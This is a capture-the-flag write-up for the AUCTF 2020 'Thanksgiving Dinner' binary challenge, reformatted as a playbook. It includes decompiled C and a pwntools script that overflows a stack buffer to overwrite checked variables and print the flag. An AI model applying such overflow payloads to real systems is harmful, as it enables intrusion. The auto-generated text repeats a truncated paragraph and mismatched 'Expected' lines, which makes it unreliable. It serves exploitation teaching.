# Thanksgiving Dinner

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2B430A69375735E2`
> Repository: apoirrier/CTFs-writeups
> Original path: AUCTF2020/PWN/ThanksgivingDinner.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/AUCTF2020/PWN/ThanksgivingDinner.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** AUCTF 2020
**Difficulty:** 

## Description

I just ate a huge dinner. I can barley eat anymore... so please don't give me too much! nc challenges.auctf.com 30011 Note: ASLR is disabled for this challenge The corresponding binary is given.

## Concept

Reproduce the documented solution for Thanksgiving Dinner and recover the flag.

## Objective

Reproduce the documented solution for Thanksgiving Dinner and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

netcat, python, pwntools, strings, ghidra

## Phases

### exploitation: Solution

When connecting to the challenge, we see a string, then we can give an input but nothing happens. Let's reverse the binary with Ghidra. main function calls function vulnerable... Function vulnerable defines a bunch of variables on the stack, prints some strings, asks for input with the highly vulnerable function gets, then checks the value of variables. If they match the predifined values, it prints the flag. Therefore the exploit is quite straightforward: we overflow the buffer to replace the v

```c
undefined4 main(void)
{
  undefined *puVar1;
  
  puVar1 = &stack0x00000004;
  setvbuf(stdout,(char *)0x0,2,0);
  puts("Hi!\nWelcome to my program... it\'s a little buggy...");
  vulnerable(puVar1);
  return 0;
}
```

**Expected:** we see a string, then we can give an input but nothing happens.

**Fallback:** When connecting to the challenge, we see a string, then we can give an input but nothing happens.

### exploitation: Solution (command 2)

When connecting to the challenge, we see a string, then we can give an input but nothing happens. Let's reverse the binary with Ghidra. main function calls function vulnerable... Function vulnerable defines a bunch of variables on the stack, prints some strings, asks for input with the highly vulnerable function gets, then checks the value of variables. If they match the predifined values, it prints the flag. Therefore the exploit is quite straightforward: we overflow the buffer to replace the v

```c
void vulnerable(void)
{
  char local_30 [16];
  int local_20;
  int local_1c;
  int local_18;
  int local_14;
  int local_10;
  
  puts("Hey I heard you are searching for flags! Well I\'ve got one. :)");
  puts("Here you can have part of it!");
  puts("<REDACTED_FLAG>");
  puts("\nSorry that\'s all I got!\n");
  local_10 = 0;
  local_14 = 10;
  local_18 = 0x14;
  local_1c = 0x14;
  local_20 = 2;
  fgets(local_30,0x24,stdin);
  if ((((local_10 == 0x1337) && (local_14 < -0x14)) && (local_1c != 0x14)) &&
     ((local_18 == 0x667463 && (local_20 == 0x2a)))) {
    print_flag();
  }
  return;
}
```

**Expected:** we see a string, then we can give an input but nothing happens.

**Fallback:** When connecting to the challenge, we see a string, then we can give an input but nothing happens.

### exploitation: Solution (command 3)

When connecting to the challenge, we see a string, then we can give an input but nothing happens. Let's reverse the binary with Ghidra. main function calls function vulnerable... Function vulnerable defines a bunch of variables on the stack, prints some strings, asks for input with the highly vulnerable function gets, then checks the value of variables. If they match the predifined values, it prints the flag. Therefore the exploit is quite straightforward: we overflow the buffer to replace the v

```python
from pwn import *

sh = remote('challenges.auctf.com', 30011)

payload = b'0'*16 + b'\x2a\x00\x00\x00' + b'\x11\x11\x11\x11' + b'\x63\x74\x66\x00' + b'\xeb\xff\xff\xff' + b'\x37\x13\x00\x00'

sh.recvuntil("got!")
sh.sendline(payload)
sh.interactive()
```

**Expected:** we see a string, then we can give an input but nothing happens.

**Fallback:** When connecting to the challenge, we see a string, then we can give an input but nothing happens.

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `AUCTF2020/PWN/ThanksgivingDinner.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/AUCTF2020/PWN/ThanksgivingDinner.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
